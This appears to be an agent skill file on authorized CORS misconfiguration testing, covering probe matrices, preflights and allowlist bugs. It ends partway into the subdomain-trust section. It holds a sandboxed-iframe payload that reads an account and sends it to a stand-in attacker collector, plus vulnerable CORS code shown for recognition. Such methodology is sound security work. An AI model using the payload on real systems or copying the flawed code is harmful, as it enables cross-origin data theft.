---
name: offensive-cors
description: CORS misconfiguration testing for authorized assessments: probe Origin reflection, null-origin trust, allowlist flaws, and credentialed cross-origin reads to validate browser same-origin boundaries. Use when an API or web app sets CORS headers, trusts cross-origin browser clients, or must be checked for credentialed data exposure to attacker origins.
---

# CORS Misconfiguration Attacks

> Systematic, authorized testing of Cross-Origin Resource Sharing: prove whether a browser will let an attacker's origin read credentialed responses it was never meant to see.

Cross-Origin Resource Sharing is the most misunderstood control in the modern web stack. It is routinely described as a security feature, configured as if it were an access-control list, and audited as if a permissive header were automatically a vulnerability. All three descriptions are wrong in ways that matter. CORS is a relaxation mechanism: it is the standardised way for a server to tell a browser, "for this response, you may waive part of the same-origin policy and let JavaScript from another origin read what I sent." Nothing in CORS decides who may send a request. Nothing in CORS authenticates anyone. The entire security weight of the mechanism rests on one question — which origins did the server choose to trust with readable, credentialed responses — and CORS misconfiguration testing is the discipline of answering that question with evidence instead of with assumptions.

That question is worth answering carefully because the failure mode is severe and quiet. When an application reflects an arbitrary `Origin` value back in `Access-Control-Allow-Origin` and also sends `Access-Control-Allow-Credentials: true`, any website the victim visits can read that victim's authenticated API responses in JavaScript: account details, messages, tokens returned in response bodies, internal data. No script injection is needed, no victim interaction beyond visiting a page, and no trace in the victim's own browsing beyond an ordinary-looking cross-origin request. James Kettle's research at PortSwigger demonstrated this pattern against real production systems, including cases where the trusted origin was the literal string `null` — an origin every attacker can produce on demand from a sandboxed iframe — and cases where a single trusted insecure subdomain silently handed an attacker the keys to the parent application.

This skill teaches the tester to work the way the protocol actually works. It starts from the same-origin policy and the Fetch Standard's CORS protocol, builds a complete mental model of simple requests, preflights, credential modes, and response-header exposure, and only then turns to the misconfiguration classes: reflected origins, `null` trust, wildcard misunderstandings, broken allowlist matching, trusted-subdomain overreach, insecure-scheme trust, preflight-free exploitation, CORS exposure on internal and localhost services, and response caching of CORS headers. Every class is paired with the exact `curl` probes that detect it and the browser proof that confirms or refutes exploitability, because with CORS the difference between a critical finding and a false positive is never the header alone — it is what a real browser, holding a real session, can actually read.

## Overview

**Level:** <kbd>Operator</kbd> · **Authorization:** <kbd>Required — gate before any active step</kbd>

| Item | Detail |
|---|---|
| Purpose | Detect, confirm, and characterise CORS misconfigurations so that credentialed cross-origin data exposure is proven in a browser or correctly dismissed as non-exploitable |
| Primary anchor | Fetch Standard (WHATWG) — CORS protocol: simple requests, preflights, credential modes, and the response-header rules a browser actually enforces |
| Other anchors | MDN Web Docs — CORS; OWASP HTML5 Security Cheat Sheet and CORS guidance; PortSwigger Web Security Academy — CORS; CWE-942 and CWE-639; James Kettle, "Exploiting CORS misconfigurations" (PortSwigger research) |
| Core tension | CORS relaxes a browser boundary, it does not create one — a permissive header is only a vulnerability when a browser will expose a sensitive, credentialed response to an origin the attacker controls |
| Core discipline | Never report a header, always report a read: every finding is a demonstrated cross-origin response read (or a precisely reasoned browser block), reproduced with controls and tied to the exact allowlist logic that produced it |

The same-origin policy is the browser's default isolation rule: a script running on one origin may send requests to another origin, but it may not read the responses, inspect most headers, or otherwise observe the result, unless the target origin opts in. An origin is the triple of scheme, host, and port — `https://app.example.com`, `https://api.example.com`, and `http://app.example.com` are three different origins. The policy exists because the browser is a confused deputy holding the user's cookies, HTTP authentication, client certificates, and network position; without it, any page could read the user's webmail, banking API, and intranet services using the user's own credentials and connectivity.

CORS is the negotiated exception to that rule. Under the Fetch Standard, when JavaScript makes a cross-origin request, the browser attaches an `Origin` header, sends the request, and then decides — based on the response's `Access-Control-Allow-Origin` and related headers — whether the calling script may see the response body and headers. For requests that fall outside the narrow "simple request" definition, the browser first sends a preflight: an `OPTIONS` request carrying `Access-Control-Request-Method` and `Access-Control-Request-Headers`, and it only sends the real request if the preflight response authorises it. The server's CORS headers are therefore instructions to the browser about readability and permission to proceed, enforced entirely client-side. A non-browser client — `curl`, a server-side script, a mobile app's HTTP library — ignores them completely, which is why CORS must never be treated as server-side access control and why a CORS finding must always be proven in a browser context.

Three facts from the protocol decide almost every real-world case, and the tester should hold them from the first probe to the final report:

- Credentials are opt-in twice. The client must request them (`fetch` with `credentials: 'include'`, or `XMLHttpRequest` with `withCredentials = true`), and the server must answer with `Access-Control-Allow-Credentials: true` and an explicit origin — a wildcard `Access-Control-Allow-Origin: *` response is never exposed to a credentialed request by a conforming browser.
- The `Origin` header is attacker-controlled input. Any logic that copies it, pattern-matches it, or looks it up carelessly is input-handling logic, and it fails in input-handling ways: reflection, substring matches, unescaped dots, scheme confusion, and special values such as `null`.
- CORS governs reading, not sending. A misconfigured or absent CORS policy does not stop cross-origin requests from being sent — simple requests in particular always reach the server — which is exactly where CORS ends and CSRF begins, and why the two disciplines must not be conflated.

> **The principle:** A finding under this skill is complete only when the tester can state: the endpoint, the request's credential mode, the exact `Origin` value sent, the exact CORS response headers returned, the allowlist behaviour inferred from the probe matrix, and the browser-observed result — data read, or data blocked and why. Anything less is a lead.

## When to use

Use this skill when any of the following applies during an authorized assessment:

- An API returns `Access-Control-Allow-Origin`, `Access-Control-Allow-Credentials`, or answers `OPTIONS` preflights, and the policy has not been validated against attacker-controlled origins.
- A web application consumes a separately hosted API — a different subdomain, port, or scheme — so a CORS policy necessarily exists and necessarily encodes trust decisions.
- Responses contain sensitive data readable by the logged-in user: account profiles, private messages, API keys or tokens in bodies, financial or health data, administrative views, or tenant data.
- Code review or configuration review shows dynamic CORS logic: origin reflection, regular-expression allowlists, subdomain wildcards, environment-dependent origin lists, or framework middleware configured per route.
- The application trusts partner, tenant, or customer subdomains, runs sibling applications on related hosts, or still serves any part of the estate over plain HTTP.
- A single-page application, mobile webview, or embedded browser component loads content that can produce unusual origins, including sandboxed iframes and `data:` documents.
- Internal, intranet, or localhost services are in scope and might be reachable from a public website through the victim's browser, including developer tools, admin panels, and local agents bound to loopback.
- Retesting a previously reported CORS issue after a fix, to confirm the allowlist logic itself changed and not only the one reported origin value stopped working.

Do not use this skill as the primary method when:

- The suspected flaw is that a cross-origin request changes state without the attacker reading anything — a forged form post, a simple-request state change, a missing anti-CSRF token. That is CSRF; use the CSRF methodology skill. CORS testing answers "can the attacker read the response," not "can the attacker cause the request."
- The target is a non-browser client relationship — server-to-server calls, native mobile apps using raw HTTP libraries, CLI tools. CORS does not apply; test authentication and authorisation directly.
- The only observation is `Access-Control-Allow-Origin: *` on a public, unauthenticated, non-sensitive response. That is the intended use of the wildcard; record it as reviewed and move on.
- The real boundary failure is missing authentication or broken object-level authorisation on the endpoint itself. CORS may widen exposure, but the primary finding belongs to the authentication or IDOR methodology.
- Permission does not cover the origins, accounts, or internal services needed to prove the read.

## Authorization & scope

> [!CAUTION]
> **Authorization gate.** Before any active step, record the target, the scope, and the permission. Do not send a single cross-origin probe until this record exists.

| Field | What to record |
|---|---|
| Target | Hostnames, API base URLs, schemes, and ports in scope, including trusted subdomains |
| Scope | Included endpoints, HTTP methods, test origins the tester controls, and environments |
| Exclusions | Endpoints, origins, third-party services, internal networks, and actions explicitly out of scope |
| Permission | Engagement name, authorizer, date window, and rules of engagement reference |
| Accounts | Test accounts, roles, and tenant IDs supplied for the assessment, with their session state |
| Attacker origin | The tester-controlled origin(s) used for browser proofs, and where they are hosted |
| Data limits | Maximum data to read as proof, prohibited data categories, and handling rules |
| Rate limits | Request-rate ceiling, concurrency ceiling, and quiet hours if any |
| Stop conditions | Errors, latency, lockouts, cache effects on other users, or business impact that require pausing |
| Contacts | Technical and escalation contacts for suspected impact |

Authorization rules:

- Authorized use only. Test only systems, accounts, and origins named in scope.
- Prove reads with test accounts and test-owned data first. A proof needs the test account's own profile or a canary record, never another user's real data.
- The browser proof runs from a tester-controlled origin against the tester's own session. Never lure, phish, or otherwise involve a real user in an exploitation proof.
- Treat internal and localhost probing as a separate scope decision: confirm explicitly that browser-mediated access to internal services is in scope before sending any probe aimed at them.
- Do not poison shared caches as a proof technique. Cache tests use unique URLs or cache-busting values belonging to the test accounts, and any suspected live cache poisoning stops testing and escalates.
- If a probe reveals that a third-party origin outside scope is trusted — a partner, a vendor, a forgotten subdomain — record the trust, do not attack the third party, and report the relationship for the authorizer to evaluate.
- Preserve the exact probe matrix: origin value sent, full response headers, and browser result. CORS findings are disputed more often than most; the matrix is the finding's foundation.

## Workflow

```mermaid
flowchart LR
    A["1 · Map the CORS surface"] --> B["2 · Probe the origin decision"] --> C["3 · Test the preflight path"] --> D["4 · Prove or refute the browser read"] --> E["5 · Extend to caching, internal services, and siblings"] --> F["6 · Characterize impact at proof depth"] --> G["7 · Document, report, and retest"]
```

### Phase 1 - Map the CORS surface

1. Enumerate endpoints that return JSON or other machine-readable data to browser clients: API routes, GraphQL endpoints, file and export downloads consumed by JavaScript, and any route answering `OPTIONS`.
2. For each endpoint, record whether it requires authentication, which credential types it accepts (cookies, `Authorization` headers, client certificates), and how sensitive the response body is for the test roles.
3. Capture a baseline: request each endpoint with no `Origin` header, with the application's own legitimate origin, and with one obviously foreign origin. Record the full CORS response headers each time.
4. Identify where CORS is implemented: a global middleware, a framework default, per-route configuration, a reverse proxy or CDN layer, or hand-written header logic in the handler. Different layers on different routes is common and is itself a risk signal.
5. Inventory the trusted-origin estate: sibling subdomains, partner origins, legacy hosts, HTTP variants, staging hosts, and tenant subdomains. The allowlist's real content is found here, not in a config file alone.
6. Prioritise: authenticated, sensitive endpoints with dynamic-looking CORS behaviour first; public static content last or not at all.

### Phase 2 - Probe the origin decision

1. Send the systematic origin matrix defined in the Techniques section: foreign origin, reflected-origin candidate, `null`, subdomain variants, prefix and suffix tricks, scheme variants, and regex-edge values.
2. Change exactly one thing per request — the `Origin` value — holding method, path, headers, and session constant, so every difference in response headers is attributable to the origin logic.
3. Record for every probe: the `Access-Control-Allow-Origin` value, whether `Access-Control-Allow-Credentials: true` is present, whether `Vary: Origin` is present, and whether the response body differs.
4. Distinguish reflection from matching: an endpoint that echoes any origin is different from one that echoes only listed origins, and the probe set must separate the two before any conclusion is drawn.
5. Repeat key probes unauthenticated and authenticated. Some frameworks emit CORS headers only on one path; the credentialed, authenticated case is the one that decides severity.

### Phase 3 - Test the preflight path

1. For non-simple methods and headers the application uses — `PUT`, `DELETE`, custom `Authorization` or tenant headers — send preflight `OPTIONS` requests with `Access-Control-Request-Method` and `Access-Control-Request-Headers` from each interesting origin.
2. Compare the preflight decision with the actual-request decision. Mismatches in both directions are findings: a strict preflight with a permissive actual response still allows simple-request exploitation, and a permissive preflight with sensitive actual responses is the classic credentialed-read setup.
3. Record `Access-Control-Allow-Methods`, `Access-Control-Allow-Headers`, and `Access-Control-Max-Age`. An over-long max-age means a permissive decision is cached by browsers and survives the fix window.
4. Check whether preflight responses vary by origin at all, and whether they are cacheable and shared — a preflight cached for one origin must never be reusable as another origin's authorisation beyond what the specification permits.

### Phase 4 - Prove or refute the browser read

1. Build the minimal browser proof: a page on the tester-controlled origin that issues a credentialed `fetch` to the target endpoint and displays or logs what it could read.
2. Run the proof in a browser holding the test account's session. Record exactly what was readable: status observable, selected headers, full body, or nothing.
3. Run the negative control: the same page against a correctly configured endpoint, or with credentials omitted, must fail to read. A proof without a control proves nothing about which control did the work.
4. Where the direct proof is blocked, state the blocking mechanism precisely — wildcard-with-credentials rejection, preflight failure, `SameSite` cookie behaviour, missing `Access-Control-Allow-Credentials` — instead of reporting a vague "not exploitable."
5. Test the special-origin proofs that apply: a sandboxed iframe producing `Origin: null`, a trusted-subdomain page if a test subdomain is available, and the HTTP-origin variant where an HTTP sibling exists.

### Phase 5 - Extend to caching, internal services, and siblings

1. Where `Vary: Origin` is missing on a reflecting or allowlist endpoint, test cache behaviour with unique test URLs: request with a trusted origin, then without, and observe whether the CORS headers persist across requests.
2. For in-scope internal or localhost services, repeat the origin matrix from a public tester origin and determine whether the service reflects or trusts arbitrary websites.
3. Sweep sibling endpoints sharing the CORS implementation: one flawed middleware usually guards the whole API, and the report should name the pattern, not just the first route found.
4. Check error responses, redirects, and alternate content types. CORS logic applied only to the success path leaves 401, 403, and redirect responses with different — sometimes more permissive — headers.

### Phase 6 - Characterize impact at proof depth

1. State the proven read precisely: which endpoint, which fields, whose test data, under which origin.
2. Reason about blast radius from the allowlist logic, not from hope: reflection means every website; `null` trust means every sandboxed context; subdomain trust means whoever controls or compromises the weakest trusted host.
3. Note the credential prerequisites honestly: whether the proof needed cookies only, whether `SameSite=Lax` or `SameSite=Strict` on the session cookie limited the proof to same-site attacker origins, and whether token-based APIs need a token the attacker cannot obtain cross-origin.
4. Identify chained value without performing it: readable anti-CSRF tokens, readable API keys in bodies, and readable internal data are impact multipliers to describe, not to use against real accounts.

### Phase 7 - Document, report, and retest

1. Assemble the evidence pack per the Evidence & reporting section: the full origin matrix, raw headers, and the browser proof with its control.
2. Write the finding against the allowlist logic: name the flawed matching rule or reflection, not only the single origin value that demonstrated it.
3. Propose the fix from the Defence notes and define the retest: the original matrix replayed, plus the variants the fix is most likely to miss — `null`, subdomain tricks, scheme downgrade, and the preflight path.
4. On retest, verify `Vary: Origin` and cache behaviour as well as the allowlist, and confirm legitimate origins still work so the fix did not simply break the application.

## Techniques

### Header mechanics the tester must read fluently

Every CORS decision is visible in a small set of headers. Reading them precisely — value, presence, absence, and variation — is the core skill; everything else in this skill is applying that reading at scale.

Request-side headers, all set by the browser and none settable by page JavaScript to arbitrary values on a cross-origin request:

| Header | Meaning |
|---|---|
| `Origin` | The serialised origin of the requesting page: scheme, host, and port, or the literal string `null` for an opaque origin. Sent on all CORS requests and on cross-origin requests generally. |
| `Access-Control-Request-Method` | Preflight only: the method the real request will use, such as `PUT` or `DELETE`. |
| `Access-Control-Request-Headers` | Preflight only: the non-simple headers the real request will carry, lowercased and comma-separated. |

Response-side headers, set by the server and interpreted by the browser:

| Header | Meaning |
|---|---|
| `Access-Control-Allow-Origin` | The single origin permitted to read this response, or `*`. Must be exactly one value; a list is invalid and browsers reject it. |
| `Access-Control-Allow-Credentials` | When `true`, the response may be exposed to a credentialed request. Absence means credentialed reads are blocked even if the origin matches. |
| `Access-Control-Allow-Methods` | Preflight response: methods permitted for the real request from this origin. |
| `Access-Control-Allow-Headers` | Preflight response: request headers permitted for the real request from this origin. |
| `Access-Control-Expose-Headers` | Response headers JavaScript may read beyond the CORS-safelisted set; without it, even an allowed read hides most headers. |
| `Access-Control-Max-Age` | How long, in seconds, the browser may cache this preflight result for the origin and URL. |
| `Vary: Origin` | Declares that the response — including its CORS headers — depends on the request's `Origin`. Its absence on a dynamic policy is a caching vulnerability waiting for a shared cache. |

Two reading rules follow. First, `Access-Control-Allow-Origin` matching is exact and complete: the browser compares the whole serialised origin, so `https://example.com.evil.com` never matches an allow value of `https://example.com` — if a server accepts the former, the flaw is in the server's matching code, which is exactly what the probe matrix hunts. Second, a missing `Access-Control-Allow-Origin` header is a complete block for cross-origin reads; testers waste hours on endpoints whose real problem is elsewhere when they skip confirming the header is present at all.

### Simple requests and why they matter offensively

A request is "simple" under the Fetch Standard when it uses `GET`, `HEAD`, or `POST`, carries only CORS-safelisted headers, and — for `POST` — uses one of three content types: `application/x-www-form-urlencoded`, `multipart/form-data`, or `text/plain`. Simple requests are sent immediately, with no preflight. The browser withholds the response from the script unless CORS allows the read, but the request itself, with cookies attached when the script opts into credentials, has already reached the server and been processed.

Offensively this splits CORS work in two:

- Read attacks need CORS to cooperate: the response must come back with a matching `Access-Control-Allow-Origin` and, for credentialed reads, `Access-Control-Allow-Credentials: true`.
- Write and state-change attacks need no CORS cooperation at all when they fit the simple-request shape. They are CSRF, and this skill's only job there is to recognise the boundary and hand over — with one exception: if the state-changing endpoint also returns sensitive data in its response and CORS lets the attacker read it, the read is a CORS finding in its own right.

The `text/plain` content type deserves special attention because it is the standard preflight bypass for JSON APIs that parse bodies leniently. A cross-origin `fetch` with `Content-Type: text/plain` and a JSON string body is a simple request — no preflight — and if the server parses the body as JSON regardless of the declared type, the attacker gets a credentialed cross-origin request to a JSON endpoint with no preflight gate at all. Whether the response is readable still depends on the CORS response headers, which is why this technique pairs with every read primitive in this skill.

### The baseline probe: establishing what normal looks like

Before any attack value is sent, three requests fix the baseline for an endpoint. Replace the host, path, and origins with the engagement's real values:

```bash
# 1. No Origin header — how the endpoint behaves for non-browser clients
curl -s -i https://api.example.com/v1/account -H "Cookie: session=TESTSESSION"

# 2. The application's own legitimate origin
curl -s -i https://api.example.com/v1/account \
  -H "Origin: https://app.example.com" \
  -H "Cookie: session=TESTSESSION"

# 3. An obviously foreign origin
curl -s -i https://api.example.com/v1/account \
  -H "Origin: https://foreign.invalid" \
  -H "Cookie: session=TESTSESSION"
```

Read the three responses side by side. If request 2 returns `Access-Control-Allow-Origin: https://app.example.com` with `Access-Control-Allow-Credentials: true` and request 3 returns no CORS headers, the endpoint has a functioning allowlist and the work moves to edge cases. If request 3 echoes the foreign origin, the endpoint reflects — stop and prove it in a browser before probing anything else. If all three return `Access-Control-Allow-Origin: *`, note whether credentials headers appear and whether the endpoint is authenticated at all; the wildcard analysis in its own section decides what that means.

### The systematic origin matrix

The matrix is the heart of this skill. Each row targets one allowlist implementation habit. Run it against every sensitive endpoint, authenticated, and record the full response headers per row:

```bash
TARGET="https://api.example.com/v1/account"
COOKIE="Cookie: session=TESTSESSION"

# Arbitrary foreign origin — reflection test
curl -s -i "$TARGET" -H "Origin: https://attacker.example" -H "$COOKIE"

# Opaque origin — sandboxed iframe / data: / file: serialisation
curl -s -i "$TARGET" -H "Origin: null" -H "$COOKIE"

# Trusted host as subdomain of attacker host — suffix-match test
curl -s -i "$TARGET" -H "Origin: https://app.example.com.attacker.example" -H "$COOKIE"

# Attacker host under trusted domain is impossible; the inverse is prefix confusion:
# trusted string appearing as a prefix of the full origin
curl -s -i "$TARGET" -H "Origin: https://app.example.com@attacker.example" -H "$COOKIE"

# Subdomain of the trusted host — subdomain-trust test
curl -s -i "$TARGET" -H "Origin: https://anything.example.com" -H "$COOKIE"

# Unrelated subdomain of the parent domain
curl -s -i "$TARGET" -H "Origin: https://attacker-controlled.example.com" -H "$COOKIE"

# Scheme downgrade — HTTP variant of an HTTPS-trusted origin
curl -s -i "$TARGET" -H "Origin: http://app.example.com" -H "$COOKIE"

# Scheme confusion — non-HTTP schemes some matchers mishandle
curl -s -i "$TARGET" -H "Origin: https://app.example.com%60attacker.example" -H "$COOKIE"

# Unescaped-dot test — a character where the allowlist regex expects a literal dot
curl -s -i "$TARGET" -H "Origin: https://appXexample.com" -H "$COOKIE"

# Substring test — trusted string anywhere in the origin
curl -s -i "$TARGET" -H "Origin: https://attacker.example/example.com" -H "$COOKIE"

# Port variation — non-default and default-port spellings
curl -s -i "$TARGET" -H "Origin: https://app.example.com:8443" -H "$COOKIE"
curl -s -i "$TARGET" -H "Origin: https://app.example.com:443" -H "$COOKIE"

# Trailing and whitespace edge cases some parsers normalise differently
curl -s -i "$TARGET" -H "Origin: https://app.example.com." -H "$COOKIE"
```

Interpretation discipline: a row "hits" only when the response's `Access-Control-Allow-Origin` equals the sent origin (or otherwise authorises it) — and it matters fully only when `Access-Control-Allow-Credentials: true` is also present on an authenticated endpoint. A hit on the reflection row is the highest-severity pattern. A hit on the `null` row, the subdomain rows, or the regex-edge rows each maps to a distinct misconfiguration class treated in the deep dives. A miss on every row, with the legitimate origin still working, is a passing result and should be reported as tested, not omitted.

### Preflight probing

Preflights decide whether non-simple requests may proceed, and they are configured separately often enough that they must be probed separately:

```bash
# Preflight for a credentialed PUT with an Authorization header, from a foreign origin
curl -s -i -X OPTIONS https://api.example.com/v1/account \
  -H "Origin: https://attacker.example" \
  -H "Access-Control-Request-Method: PUT" \
  -H "Access-Control-Request-Headers: authorization, content-type"

# The same preflight from the legitimate origin — the control
curl -s -i -X OPTIONS https://api.example.com/v1/account \
  -H "Origin: https://app.example.com" \
  -H "Access-Control-Request-Method: PUT" \
  -H "Access-Control-Request-Headers: authorization, content-type"
```

Read `Access-Control-Allow-Origin`, `Access-Control-Allow-Credentials`, `Access-Control-Allow-Methods`, `Access-Control-Allow-Headers`, and `Access-Control-Max-Age` in both responses. Then verify behaviour, not just headers: a browser proof that attempts the real non-simple request is the only conclusive test, because some stacks answer preflights permissively at a proxy layer while the application applies stricter logic to the actual request, and vice versa.

## Deep dive: Reflected arbitrary origin with credentials

This is the canonical CORS vulnerability, the pattern behind CWE-942 (Permissive Cross-domain Policy with Untrusted Domains) in its most direct form. The server reads the request's `Origin` header and copies it, unvalidated, into `Access-Control-Allow-Origin`, while also sending `Access-Control-Allow-Credentials: true`. The browser's checks all pass for any origin, because the server has effectively told the browser that whichever origin is asking is trusted. Any website can then read the victim's authenticated responses.

How the code usually gets written:

```javascript
// Vulnerable pattern (Node/Express style, shown for recognition in code review)
app.use((req, res, next) => {
  const origin = req.headers.origin;
  if (origin) {
    res.setHeader('Access-Control-Allow-Origin', origin);
    res.setHeader('Access-Control-Allow-Credentials', 'true');
    res.setHeader('Vary', 'Origin');
  }
  next();
});
```

The developer's intent is almost always innocent: "our front end runs on several hosts, so echo back whatever origin called us." The intent fails because `Origin` is not evidence of identity — it is a claim made by the requesting context, and for an attacker's page it claims the attacker's origin truthfully. Reflection is trust granted to whoever asks.

Detection is the first two matrix rows:

```bash
curl -s -i https://api.example.com/v1/account \
  -H "Origin: https://attacker.example" \
  -H "Cookie: session=TESTSESSION" | grep -i "access-control\|^HTTP"

# Expected vulnerable response headers:
# Access-Control-Allow-Origin: https://attacker.example
# Access-Control-Allow-Credentials: true
```

Confirmation requires the browser proof from the Tooling section: a credentialed `fetch` from `https://attacker.example` (the tester's real controlled origin standing in for it) that displays the test account's response body. Header reflection on an unauthenticated endpoint, or reflection without the credentials header, is a weaker result and must be reported as such: without `Access-Control-Allow-Credentials: true`, the attacker's script can read only what an unauthenticated request returns, which may still matter for internal-network endpoints but is not the credentialed account-takeover-grade read.

Variants the matrix must separate:

- Reflection only for some routes. Login, SSO callback, and file-download routes often carry hand-written headers that differ from the API middleware. Test each route family.
- Reflection only when a cookie or header is present. Some code reflects only for "API clients," keyed off a custom header the attacker can also send cross-origin in a simple request — or cannot, if the header triggers a preflight that then fails. Test both.
- Reflection with a credentials omission on preflight but not on the actual response, which still allows simple-request reads of `GET` endpoints. Preflight strictness does not rescue a permissive `GET`.

## Deep dive: The `null` origin

The `Origin` header value `null` is not an error and not an absence. It is the serialised form of an opaque origin, and browsers send it in real, attacker-reachable situations:

- A document loaded in a sandboxed iframe without the `allow-same-origin` token has an opaque origin, so its requests carry `Origin: null`.
- Redirects can produce `null` in some cross-origin redirect chains, because the origin of the initiating context is not propagated after certain redirect steps.
- Documents from `data:` URLs and `file://` pages have opaque origins and send `Origin: null` on requests.
- Privacy-sensitive contexts where the browser deliberately withholds the real origin also serialise as `null`.

The attacker's recipe is therefore trivial and needs no special infrastructure:

```html
<!-- Attacker page: a sandboxed iframe generates requests with Origin: null -->
<iframe sandbox="allow-scripts" srcdoc="
  <script>
    fetch('https://api.example.com/v1/account', { credentials: 'include' })
      .then(r => r.text())
      .then(t => fetch('https://collector.attacker.example/log', { method: 'POST', body: t }));
  </script>
"></iframe>
```

If the server's allowlist contains the string `null` — typically because a developer added it to make local files, sandboxed widgets, or a PDF viewer work during development — every attacker on the web inherits that trust, because every attacker can mint an opaque origin at will. Kettle's research documented exactly this against production systems, including a case where trusting `null` was the deliberate configuration, not an accident.

Testing is one matrix row, but read it with care:

```bash
curl -s -i https://api.example.com/v1/account \
  -H "Origin: null" \
  -H "Cookie: session=TESTSESSION" | grep -i "access-control"

# Vulnerable:
# Access-Control-Allow-Origin: null
# Access-Control-Allow-Credentials: true
```

A response of `Access-Control-Allow-Origin: null` without the credentials header is not exploitable for credentialed reads, and a server that never echoes `null` but lists it internally for non-credentialed public content may be acceptable. The finding requires the same browser discipline as reflection: prove the sandboxed-iframe read with a test account, or report the header observation at its true, lower weight. Note also the inverse trap — some frameworks treat a *missing* `Origin` header as the string `null` internally, so test both the literal `null` value and the absent header, and record which one the server authorises.

## Deep dive: Wildcard misunderstandings

`Access-Control-Allow-Origin: *` means "any origin may read this response without credentials." The Fetch Standard is explicit: for a credentialed request, a wildcard response must not be exposed — the browser blocks the read even if `Access-Control-Allow-Credentials: true` is also present, because the wildcard does not satisfy the credentialed-mode check. This single rule generates more confused code and more confused reports than any other in CORS.

What developers believe, and what happens:

- Belief: "`*` plus credentials gives our app flexibility." Reality: credentialed reads fail in every conforming browser. The application breaks, users complain, and the developer "fixes" it by switching to origin reflection — converting a non-working configuration into a critical vulnerability. When an assessment finds reflection, check the change history or ask: wildcard-to-reflection is a known migration path.
- Belief: "`*` on an authenticated API is automatically critical." Reality: if the API authenticates with an `Authorization: Bearer` token that JavaScript must possess, a wildcard alone does not hand that token to other origins — the attacker does not have the victim's token. The wildcard finding is real only when ambient credentials (cookies) are in play *and* the browser would expose the response, which the credentialed-wildcard rule prevents, or when the "authenticated" endpoint is actually reachable unauthenticated. Report the mechanism, not the slogan.
- Belief: "We return `*` but also check origins on the server." Reality: if the check exists, the wildcard is decoration; if it does not, see above. Verify with the matrix, not with the configuration file.
- Belief: "A wildcard on one header is contained." Reality: stacks that emit `Access-Control-Allow-Origin: *` alongside reflected `Access-Control-Allow-Headers` or `Access-Control-Allow-Methods` in preflight responses can still enable cross-origin *requests* with attacker-chosen headers — relevant to CSRF-style impact and to request-smuggling-adjacent confusion, and worth recording even when reads are blocked.

The tester's wildcard protocol:

```bash
# Wildcard present — now establish whether credentials change anything
curl -s -i https://api.example.com/v1/account \
  -H "Origin: https://attacker.example" \
  -H "Cookie: session=TESTSESSION" | grep -i "access-control"

# If the endpoint uses bearer tokens, repeat with a test token and note that
# the token itself is the boundary, not CORS:
curl -s -i https://api.example.com/v1/account \
  -H "Origin: https://attacker.example" \
  -H "Authorization: Bearer TESTTOKEN" | grep -i "access-control"
```

Then state the conclusion in browser terms: "wildcard, credentialed read blocked by the browser; endpoint relies on bearer tokens not available cross-origin; no CORS finding, authentication findings considered separately" — or, where cookies plus a per-request origin check failure combine, the precise exploitable path. Precision here is what separates an Operator-level report from a scanner echo.

## Deep dive: Allowlist matching flaws — regex, prefix, suffix, substring

Most production CORS flaws are not raw reflection. They are matching bugs: an allowlist exists, a developer wrote a check, and the check accepts more than the list. The bug classes below are ordered by how often they appear in real code, and each maps to specific matrix rows.

### Suffix matching without a boundary

```python
# Vulnerable pattern: endswith without requiring the dot boundary
if origin.endswith("example.com"):
    allow(origin)
```

`https://notexample.com` and `https://evil-example.com` — wait, precision matters: `endswith("example.com")` accepts `https://attackerexample.com`, a domain anyone can register, because the check never required the character before `example.com` to be a dot or the start of the string. The correct form anchors on `.example.com` for subdomains plus an exact match for the apex. Probe: register-shaped values such as `https://attackerexample.com` and `https://example.com.attacker.example` distinguish suffix flaws from subdomain trust.

### Prefix matching

```python
# Vulnerable pattern: startswith on the trusted string
if origin.startswith("https://app.example.com"):
    allow(origin)
```

An origin is scheme, host, and port; a string that merely *starts with* the trusted origin is not the trusted origin. `https://app.example.com.attacker.example` starts with the trusted string and is fully attacker-controlled. Probe row: `Origin: https://app.example.com.attacker.example`.

### Substring matching

```python
# Vulnerable pattern: containment anywhere in the string
if "example.com" in origin:
    allow(origin)
```

Now `https://attacker.example/example.com`, `https://example.com.attacker.example`, and userinfo-shaped values such as `https://app.example.com@attacker.example` all pass, because the trusted text appears somewhere. In the userinfo case the *actual host* is `attacker.example` — the browser serialises the origin of an `https://user@host` URL as the host's origin, so if the server parses the `Origin` header with a naive string search while the browser parsed it as a URL, the two parsers disagree and the attacker lives in the disagreement. Probe rows: the substring and `@` values from the matrix.

### Unescaped dots in regular expressions

```python
# Vulnerable pattern: dots in a regex match any character
import re
ALLOWED = re.compile(r"^https://app\.example\.com$")   # correct: escaped
ALLOWED_BAD = re.compile(r"^https://app.example.com$") # dot matches any char
```

With the unescaped pattern, `https://appXexample.com` — a registrable domain — matches, because `.` matches `X`. The same flaw hides in patterns built by interpolating hostnames into regexes without escaping. Probe row: replace each dot position in the trusted host with another character, one at a time: `https://appXexample.com`, `https://app.exampleXcom`.

### Missing anchors

A pattern like `https://app.example.com` with no `^` and no `$` is a substring search wearing a regex's clothes; it matches anywhere in a longer origin string. Probe with the trusted origin embedded in a longer attacker string, before and after: `https://app.example.com.attacker.example` and a value with the trusted origin in a path-like suffix.

### Scheme confusion

Matching that checks the host but not the scheme — or that parses the origin with `in`, `contains`, or a host-only extraction — accepts `http://app.example.com` for an application that only ever intended `https://app.example.com`, and occasionally accepts exotic serialisations. Scheme handling is treated fully in its own deep dive; the matching point here is that the comparison unit must be the *whole serialised origin*, scheme included, compared as an exact string against the allowlist. Any comparison smaller than the whole origin — host only, domain only, substring — is a flaw class waiting for its probe.

### Case, port, and trailing-dot normalisation

Origins are serialised in lowercase for scheme and host, with default ports omitted. Servers that compare raw strings against lists built from configuration in a different normal form create two failure directions: legitimate origins rejected (availability bug, pressures developers toward reflection) and attacker spellings accepted when the server's parser and the browser's parser normalise differently — trailing-dot hosts (`https://app.example.com.`), explicit default ports (`https://app.example.com:443`), and mixed-case hosts are the standard probes. None of these is a finding until the browser proof shows the browser agrees the response belongs to an origin the attacker can actually obtain; a server accepting `https://app.example.com:443` is accepting the same origin spelled explicitly, which is correct behaviour, and reporting it as a flaw is a false positive the Operator must avoid.

## Deep dive: Trusted-subdomain overreach

An allowlist entry for `*.example.com`, or a matcher that accepts any subdomain of the parent domain, extends the application's trust to every present and future subdomain — including the marketing site on a shared CMS, the forgotten staging host, the support portal run by a third-party vendor on a CNAME, and any subdomain an attacker can claim through a dangling DNS record. The CORS policy may be implemented flawlessly and still be a vulnerability, because the trust decision itself is too broad. This is the second pattern Kettle's research emphasised: the exploit path runs through the weakest trusted origin, not through the API's own code.

Assessment method:

